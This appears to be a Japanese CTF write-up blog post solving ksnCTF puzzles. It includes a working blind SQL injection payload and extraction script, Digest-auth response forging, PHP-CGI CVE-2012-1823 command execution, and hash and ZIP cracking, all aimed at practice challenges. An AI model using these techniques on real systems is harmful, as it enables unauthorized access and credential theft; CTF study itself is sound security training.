+++
title = "Ksnctf writeup"
date = 2026-11-06T23:57:00+09:00
description = "解き次第書く 全部自力で解いたわけではない。"
draft = false
[extra]
katex = true
+++

解き次第書く 全部自力で解いたわけではない。
# 2 Easy Cipher
ただのROT13

# 3 Crawling Chaos
与えられるURLにあるhtmlのスクリプトがうーにゃーしている。
スクリプトを切り出してnodeで実行するとエラーが出るものの、デコードしてくれる。
```javascript
PS C:\ksnCTF\CrawlingChaos> node .\unya.js
undefined:3
$(function(){$("form").submit(function(){var t=$('input[type="text"]').val();var p=Array(70,152,195,284,475,612,791,896,810,850,737,1332,1469,1120,1470,832,1785,2196,1520,1480,1449);var f=false;if(p.length==t.length){f=true;for(var i=0;i<p.length;i++)if(t.charCodeAt(i)*(i+1)!=p[i])f=false;if(f)alert("(」・ω・)」うー!(/・ω・)/にゃー!");}if(!f)alert("No");return false;});});
^

ReferenceError: $ is not defined
<OMIT....>
```

`array`を取り出していい感じに計算してやるとフラグ
```python
array = [70, 152, 195, 284, 475, 612, 791, 896, 810, 850, 737, 1332, 1469, 1120, 1470, 832, 1785, 2196, 1520, 1480, 1449]

for i in range(len(array)):
    print(chr(int(array[i] / (i+1))), end='')

```
# 5 Onion
BASE64と思われる文字列が与えられる。
数回デコードを繰り返すと以下の文字列になる。
```
begin 666 <data>
51DQ!1U]&94QG4#-3:4%797I74$AU
 
end
```
一行目をググるとuuencodeでエンコードされている文字列らしい

[decoder](https://www.motohasi.net/Misc/UUConv.php)

# 6 Login
与えられるURLにアクセスするとログインフォームがある。
いつものSQLインジェクションをするとページのソースコードが表示された。

![](/images/ksnctf6-1.png)

![](/images/ksnctf6-2.png)

```PHP
<?php
    function h($s){return htmlspecialchars($s,ENT_QUOTES,'UTF-8');}
    
    $id = isset($_POST['id']) ? $_POST['id'] : '';
    $pass = isset($_POST['pass']) ? $_POST['pass'] : '';
    $login = false;
    $err = '';
    
    if ($id!=='')
    {
        $db = new PDO('sqlite:database.db');
        $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_SILENT);
        $r = $db->query("SELECT * FROM user WHERE id='$id' AND pass='$pass'");
        $login = $r && $r->fetch();
        if (!$login)
            $err = 'Login Failed';
    }
?><!DOCTYPE html>
<html>
  <head>
    <meta charset="utf-8">
    <title>q6q6q6q6q6q6q6q6q6q6q6q6q6q6q6q6</title>
  </head>
  <body>
    <?php if (!$login) { ?>
    <p>
      First, login as "admin".
    </p>
    <div style="font-weight:bold; color:red">
      <?php echo h($err); ?>
    </div>
    <form method="POST">
      <div>ID: <input type="text" name="id" value="<?php echo h($id); ?>"></div>
      <div>Pass: <input type="text" name="pass" value="<?php echo h($pass); ?>"></div>
      <div><input type="submit"></div>
    </form>
    <?php } else { ?>
    <p>
      Congratulations!<br>
      It's too easy?<br>
      Don't worry.<br>
      The flag is admin's password.<br>
      <br>
      Hint:<br>
    </p>
    <pre><?php echo h(file_get_contents('index.php')); ?></pre>
    <?php } ?>
  </body>
</html>
```


現時点でわかっていることは以下の通り。
- Adminのパスワードがフラグであり、ksnCTFのフラグ形式は`FLAG_<アルファベットと数字>`である。
- ログインに成功するとソースコードが表示される。

これよりBlindSQLInjectionが可能であると仮定し、検証を行った。
パスワードの1文字目はフラグ形式より、`F`である。そのため、DBのパスワードの1文字目が`F`であればTRUEになるようなクエリをソースコードを参考に考える。

`subster`関数とサブクエリを用いて、パスワードから1文字目を取り出して`F`と比較すればTRUEになる。よって以下のクエリが出来上がる。
```SQL
SELECT * FROM user WHERE id='$id' AND pass='' OR 'F'=substr((select pass from user where id='admin'),1,1); --
```
上記のクエリから不要な部分を取り除いて投げると、ソースコードが表示されSQLInjectionに成功した。

この結果より、パスワードに適切な一文字を追加->サイトに投げる->結果によって次の桁に進むor進まずに次に試す文字を変える。
を自動で試すスクリプトを書いた。

```python
import requests
import string

url = 'https://ctfq.u1tramarine.blue/q6/'
allString = string.ascii_letters + string.digits
flagLen = 5
flagStr = ''
for i in range(1, 21):
    for j in range(len(allString)):
        tmp = flagStr
        tmp += allString[j]
        SQL = "' OR 'FLAG_" + tmp +"'=substr((select pass from user where id='admin'),1," + str(flagLen + i) +"); --"

        data = {'id': 'admin', 'pass': SQL}
        response = requests.post(url=url, data=data)
        if 'Congratulation' in response.text:
            #print(response.text)
            print('FLAG_' + tmp)
            flagStr = tmp

```

フラグでた
```
PS C:\ksnCTF\Login> python .\blindSQLinjection.py
FLAG_K
FLAG_Kp
FLAG_KpW
FLAG_KpWa
FLAG_KpWa4
FLAG_KpWa4j
<OMIT...>
```

# 7 Programming
C++のソースが与えられるが何か変。
```c++
#include   	 	<stdio.h>    
	
     	#include  	  <string.h>	
	
  int   	  	main		 
	()
   {   	const		char 	* 
s	=
 "     	    " 
"0123456789"	
"     "
	
"		   "
"			         							  				 			 "    	  
	 "ABCDEFGHIJ" 	;
<OMIT...>
```

とりあえずコンパイルして実行。
```
PS C:\ksnCTF\Programming> .\a.exe
FROG_This_is_wrong_:(
```
うるさい。

「プログラミング + 空白」というと難解言語の[WhiteSpace](https://ja.wikipedia.org/wiki/Whitespace)が思い浮かぶ。

ググると[IDE](https://vii5ard.github.io/whitespace/)がみつかる。

貼り付けて実行するとPINを求められる。

![](/images/ksnctf7-1.png)

よくわからんので右側のDebugにあるPINっぽいのを入れてみる。

![](/images/ksnctf7-2.png)

でた。

# 8 Basic is secure?
与えられたpcapを見ると、とあるサイトに対してBasic認証でログインしている。
Basic認証はIDとパスワードをBASE64エンコードして送っているだけなので該当のパケットからBASE64文字列を取り出してデコードする。

# 9 Digest is secure!
与えられたpcapを見るとサイトに対してDigest認証でログインしている。また、ログイン後にhtdigestにアクセスしている。

Digest認証においてクライアントが計算するResponseは以下のように求める。[引用](https://ja.wikipedia.org/wiki/Digest%E8%AA%8D%E8%A8%BC)
```
A1 = ユーザ名 ":" realm ":" パスワード
A2 = HTTPのメソッド ":" コンテンツのURI
response = MD5( MD5(A1) ":" nonce ":" nc ":" cnonce ":" qop ":" MD5(A2) )
```

上記のうち、MD5(A1)については、htdigestの3要素目にある。

```
GET /q9/htdigest HTTP/1.1
Host: ctfq.u1tramarine.blue
Connection: keep-alive
Authorization: Digest username="q9", realm="secret", nonce="HHj57RG8BQA=4714c627c5195786fc112b67eca599d675d5454b", uri="/q9/htdigest", algorithm=MD5, response="e9654c012dc42f9f78f81a685073df98", qop=auth, nc=00000003, cnonce="1064eaa9478a0396"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.182 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: ja


HTTP/1.1 200 OK
Server: nginx
Date: Wed, 24 Feb 2021 09:48:08 GMT
Content-Length: 42
Connection: keep-alive
Authentication-Info: rspauth="6b566f396d663a64270caed9ec55e44d", cnonce="1064eaa9478a0396", nc=00000003, qop=auth
Last-Modified: Wed, 24 Feb 2021 09:43:22 GMT
ETag: "2a-5bc11dd9be280"
Accept-Ranges: bytes

q9:secret:c627e19450db746b739f41b64097d449
```

Responseの計算に必要な要素を整理する。
- A1：パスワードが不明
- A2：求められる
- response
    - MD5(A1)：わかる
    - nonce：アクセス時にサーバーから送られる
    - nc：response送信時にクライアントが一緒に送る
    - cnonce：上と同じ
    - qop：nonceと同じ
    - MD5(A2)：求められる


よってBurpを使ってパスワード送信時にInterceptしてresponseを書き換えてやる。

計算スクリプトは以下。変わる値は消している。
```python
import hashlib

md5_A1 = 'c627e19450db746b739f41b64097d449'

A2 = 'GET:/q9/flag.html'
md5_A2 = hashlib.md5(A2.encode()).hexdigest()
print(md5_A2)

nonce = ''
nc = '00000002'
cnonce = ''
qop = 'auth'

response=md5_A1 + ':' + nonce + ':' + nc + ':' + cnonce + ':' + qop + ':' + md5_A2
print(response)
md5_response = hashlib.md5(response.encode()).hexdigest()
print(md5_response)
```

# 10 #!
SHEBANG

# 12 Hypertext Preprocessor

URLにアクセスすると以下の文字列が表示されている。
2012:1823:20:26:02:07:09:27:57:12:40:02:25

なお、「20:26:」以降はUTCっぽい

UTCではない最初の「2012:1823」でググるとCVEで、[解説](https://blog.tokumaru.org/2012/05/php-cgi-remote-scripting-cve-2012-1823.html)があった。

脆弱性の判別としてURLに`-s`をつけてアクセスするとソースコードが表示されたため、cve-2012-1823に対して脆弱である。

![](/images/ksnctf12-1.png)

徳丸先生の[Poc](https://blog.tokumaru.org/2012/05/php-cgi-remote-scripting-cve-2012-1823.html)を参考にpassthru()でコマンドを投げつけると実行された。あとはcatするだけで良い。

![](/images/ksnctf12-2.png)

# 14 John
以下ようなのユーザ名とハッシュ値の組が与えられる。また、問題名のJohnよりこの問題はJohn The Ripperを使用してハッシュをクラックする問題だと予想した。

```
user00:$6$Z4xEy/1KTCW.rz$Yxkc8XkscDusGWK<略>
user01:$6$ffl1bXDBqKUiD$PoXP69PaxTTX.cgz<略>
...
```

また、最後のuser99で辞書ファイルのURLが与えられている。

```
user99:$6$SHA512IsStrong$DictionaryIsHere.http//ksnctf.sweetduet.info/q/14/dicti0nary_8Th64ikELWEsZFrf.txt:15491:0:99999:7:::
```

クラックする。

```
┌──(kali㉿kali)-[~/CTF/ksnctf/John]
└─$ john j.txt --wordlist=dicti0nary_8Th64ikELWEsZFrf.txt 
Warning: only loading hashes of type "sha512crypt", but also saw type "HMAC-SHA256"
Use the "--format=HMAC-SHA256" option to force loading hashes of that type instead
Using default input encoding: UTF-8
Loaded 21 password hashes with 21 different salts (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Cost 1 (iteration count) is 5000 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
ultimate         (user08)     
ADDITIONAL       (user02)     
QUESTION         (user16)     
opinion          (user15)     
karaoke          (user17)     
zero             (user19)     
HELD             (user10)     
floating         (user13)     
DELIGHT          (user20)     
JENNY            (user09)     
GENDER           (user03)     
FREQUENT         (user00)     
__________       (user04)     
SUFFERS          (user11)     
SPIRITS          (user06)     
strange          (user18)     
applies          (user05)     
zecht            (user14)     
independent      (user07)     
LATTER           (user01)     
LEAVE            (user12)     
21g 0:00:00:02 DONE (2026-10-25 05:00) 7.894g/s 1143p/s 14957c/s 14957C/s nineteen..ADMIRATION
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```


user00から、user03までの単語を順番に並べてみると、

FREQUENT

LATTER

ADDITIONAL

GENDER

となり、イニシャルがFLAGになった。同様にuser00からuser20までの単語を順番に並べてフラグ獲得。

# 16 MathⅠ
RSAの計算問題っぽい。$e,n,c$が与えられており、$n$の素因数分解に成功して、$p,q$が与えられている。

$\phi(N)=(p-1)(q-1)$および、$ed\equiv1\pmod{\phi(N)}$となる$d$を求めることで平文が計算できる。

[参考](https://www3.cuc.ac.jp/~miyata/mathprg/nt/invmod.html)より、この$d$はモジュラ逆数というらしい。

pythonの組み込み関数の[pow\(\)](https://docs.python.org/ja/3/builtins/functions.html#pow)でモジュラ逆数が計算できるとのこと。

やってみる。
```python
e = 65537
n = 15173302362629...
c = 22554959262849...

p = 34111525225922...
q = 44481453884385...

n = p*q

phiN = (p - 1) * (q - 1)

d = pow(e, -1, phiN)
print(d)
```

```powershell
PS G:\ksnCTF\Math1> python .\test.py
12745786985480...
```

正常に$d$が計算できたので平文$m$も計算する。
平文$m$は次の式で計算できる。

$m\equiv c^d\pmod{N}$

先程のプログラムに追記する。なお、$m$の文字化方法は問題文に書いてあるものを使用するとエラーが起きるので変更している。

```python
m = pow(c, d, n)

hex_str = "%0512x" % m
print (bytes.fromhex(hex_str))
```

```powershell
PS G:\ksnCTF\Math1> python .\test.py
b'This is 4096bit RSA.\nThe flag is FLAG_NbZ6g.....
```

# 17 MathⅡ

暗号学において、モジュロ演算はどれほど重要か？　とのこと。

巨大な整数$x$と、$y^{101} = x$を満たす値$y$を求める必要がある。

ここで、$y$を求める方法を考えてみると以下の2つを思いつく。
- $y$の値を二分探索で探す。
- 純粋に$y=\sqrt[101]{x}$を計算する。

今回は二分探索で探してみる。y_maxの値は101乗してxを超えそうな値なら何でも良い（はず）
```python
x = 27480400234..........

y_min = 0
y_max = 10**50

while(1):
  # 範囲の真ん中を基準に設定。
  y_now =(y_min + y_max) // 2
  print('y=',y_now)
  # 101乗する。
  x_tmp = pow(y_now, 101)

  # xの値を超えたら、範囲の最大値を現在の基準に設定して、範囲を前半のみにする。
  if(x_tmp > x):
      y_max = y_now
      continue

  # xの値未満なら、範囲の最小値を現在の基準に設定して、範囲を後半のみにする。
  if(x_tmp < x):
      y_min = y_now
      continue

  # xと同じなら、計算完了。
  if(x_tmp == x):
      break
```

```powershell
G:\ksnCTF\Math2> python .\solver.py
y= 50000000000000000000000000000000000000000000000000
y= 25000000000000000000000000000000000000000000000000
y= 12500000000000000000000000000000000000000000000000
<略>
y= 545783032743911043438387247245888260278
.
.
.
y= 54578303274<略>
```

# 18 USB flash drive
.imgファイルが入ったzipが与えられる。

![](/images/ksnctf18-1.png)

このimgをFTK Imagerで開くと削除されたと思われる「Liberty Leading the People.jpg」が見つかる。

![](/images/ksnctf18-2.png)

File Listに存在する6つのファイルを開いてみるとフラグが分割されていた。

![](/images/ksnctf18-3.png)
![](/images/ksnctf18-4.png)

# 19 ZIP de kure
暗号化zipの中に、flag.htmlとStandard-lock-key.jpgの2つのファイルがある。
![alt text](/images/ksnctf19-1.png)


ファイル名以外にヒントがないので、jpgのファイル名をググると、同名のファイルを[wikipedia](https://ja.wikipedia.org/wiki/%E3%83%95%E3%82%A1%E3%82%A4%E3%83%AB:Standard-lock-key.jpg)で見つけた。

これより、既知平文攻撃が可能だと仮定して攻撃した。[参考](https://sanya.sweetduet.info/understandzip/understandzip.pdf)

[pkcrack](https://github.com/keyunluo/pkcrack)を使用して攻撃を行う。

- -c：暗号化zip内の平文が判明しているファイルの名前
- -C：暗号化zip
- -p：平文のファイル
- -d：暗号化を解いたzipファイルの出力先
```
PS G:\pkcrack-master\pkcrack-master\bin> pkcrack.exe -c Standard-lock-key.jpg -C G:\ksnCTF\zip\flag.zip -p G:\ksnCTF\zip\Standard-lock-key.jpg -d test.zip
Files read. Starting stage 1 on Tue Nov  3 22:43:27 2026
Generating 1st generation of possible key2_255975 values...done.
Found 4194304 possible key2-values.
Now we're trying to reduce these...
Lowest number: 986 values at offset 248213
Lowest number: 948 values at offset 248202
＜略＞
Stage 2 completed. Starting zipdecrypt on Tue Nov  3 22:43:38 2026
Decrypting flag.html (250d8b78ce908fe210d7c091)... OK!
Decrypting Standard-lock-key.jpg (037d8119e2c2884a4a665d91)... OK!
Finished on Tue Nov  3 22:43:38 2026
```

復号したzipのflag.htmlにフラグ


# 20 GOO913
円周率の連続した桁で最初に見つかる10桁の素数がフラグとのこと。

10桁ということは最大で、9,999,999,999 -> 約100億である。このような大きい値を素直に2以上の数で割っていく素数判定方は誤りではないが、円周率のどこにあるかわからない素数を見つけるのには適していない。

素数判定法で適当にググると、Wheel factorizationという方法が見つかった。[参考](https://qiita.com/ppza53893/items/e0f464340d6f97760cd5#4-wheel-factorization%E3%82%92%E4%BD%BF%E3%81%86)

この判定法の解説は省略するが、素直に数値を割っていく方法よりも十分に高速である。

計算プログラム
```python
pi="141592653...<2000桁程度の円周率>"

def trial_wheel_factorize(n: int):
    assert n > 1
    if n in [2, 3, 5]:
        return True
    elif n%2 == 0 or n%3 == 0 or n%5 == 0:
        return False
    i = 7
    c = 0
    wheel = [4, 2, 4, 2, 4, 6, 2, 6]
    while i < n**0.5+1:
        if n%i == 0:
            return False
        i += wheel[c%8]
        c += 1
    return True

i=0
while(1):
    #円周率を先頭から10桁切り出す
    num = int(pi[i:i+10])
    print(num)
    if trial_wheel_factorize(num):
        print(num)
        break
    i += 1
```

# 22 Square Cipher
大文字・小文字が混ざったアルファベット列が大量に与えられる。
```
oomktvziqtaovmmpxzoqrzsxlpwpgoj
uDQEMISYnnVYnvyWRhHsDXnSCXAVVZj
tZbknedErdpvAwQWpUiLqOxIqpafvXp
dXoAVWcKppbEPuaqmXWjXJwRoRFOoEg
<略>
```

一瞬BASE64のように見えたが、実は大文字を1、小文字を0として置換してやるとQRコードになるらしい。

適当に正規表現を使って置換したあとに、1の場合は黒塗りにする条件付き書式を設定したエクセル方眼紙にぶち込んでみる。


![](/images/ksnctf22-1.png)

適当に読み込むとフラグが入っている。

# 24 Rights out
EXEが与えられる。起動すると矢印が書かれた25個のボタンが現れる。

![](/images/ksnctf24-1.png)

適当なボタンをクリックしてみると、押したボタンとその四方のボタンが灰色になった。
おそらく、ある順番で押すと全部が灰色になって、フラグが出てくるっぽいが、めんどくさいのでEXEを解析する。
![](/images/ksnctf24-2.png)

まずは、[Detect It Easy](https://github.com/horsicq/detect-it-easy)で開いてみると、これは.NETで書かれたプログラムということが判明した。
![](/images/ksnctf24-3.png)

.NETのプログラムはソースコードを復元することができるため、[ILSpy](https://github.com/icsharpcode/ilspy)で開いてソースコードを確認してみる。

![](/images/ksnctf24-4.png)

怪しすぎるcheck関数を発見した。
どうやら、`array2`の各要素に対して、`array[インデックス % 8]`をXORして、それをacsii変換しているっぽい。

適当にpythonで復号してみる。

```python
array = [1,7,16,11,14,19,20,18]

array2 = [85,111,117,43,104,127,117,117,33,110,99,43,72,95,85,85,94,66,120,98,79,117,68,83,64,94,39,65,73,32,65,72,51]

text = ""

for j in range(0, len(array2)):
    text += chr(array2[j] ^ array[j % len(array)])

print(text)
```

```powershell
PS G:\ksnCTF\Rightsout> python .\solver.py
The flag is FLAG_Eh<略>
```

# 25 Reserved
タイトル及び、与えられた文字列から何らかのプログラミング言語の予約語に関する問題っぽい。

```
length q chr uc and print chr ord uc qw....
```

とりあえずVSCodeにコピーしてみると、Perlとしてシンタックスハイライトされた。

![](/images/ksnctf25-1.png)

言語が判明したらこっちのもの。ローカルにPerl環境がなかったのでオンラインの実行環境で実行する。

![](/images/ksnctf25-2.png)

# 28 Lo-Tech Cipher
zipファイルが与えられる。中身は2枚のpng

![](/images/ksnctf28-1.png)

どちらもノイズのような画像だった。こういうのはXORしたくなるよね。
![](/images/ksnctf28-2.png)

![](/images/ksnctf28-3.png)
最後のshareはZIP内にあるとのこと。

secret.zip内を検索すると、ファイルの先頭にPNGがあるのがわかった。
![](/images/ksnctf28-4.png)

取り出して先程の2枚と重ねるとフラグ。※3枚の画像のXORをとるのがめんどくさそうだったのでGIMPでシンプルに重ねている。

![](/images/ksnctf28-5.png)

# 29 Double Blind
このdocxの著者は誰かとのこと。

docxはzipであるため、拡張子をzipに変更して解凍してファイルを漁ってみる。

word/document.xmlに画像のファイルパスが存在し、そのパスのユーザ名の位置にフラグ。
LとAの間のxはいらない。

```xml
....
<pic:nvPicPr>
    <pic:cNvPr id="0" name="Picture 2"
        descr="C:\Users\FLxAG_NTS<略>\Documents\paper\P is equal to NP\remove_x\200px-Complexity_subsets_pspace.svg.png" />
    <pic:cNvPicPr>
        <a:picLocks noChangeAspect="1" noChangeArrowheads="1" />
    </pic:cNvPicPr>
</pic:nvPicPr>
....
```

## 参考
LibreOffice Writerの場合、docxを開いて、画像のプロパティ→アクセシビリティの「説明」を確認すると解凍せずにフラグを入手できる。

![](/images/ksnctf29-1.png)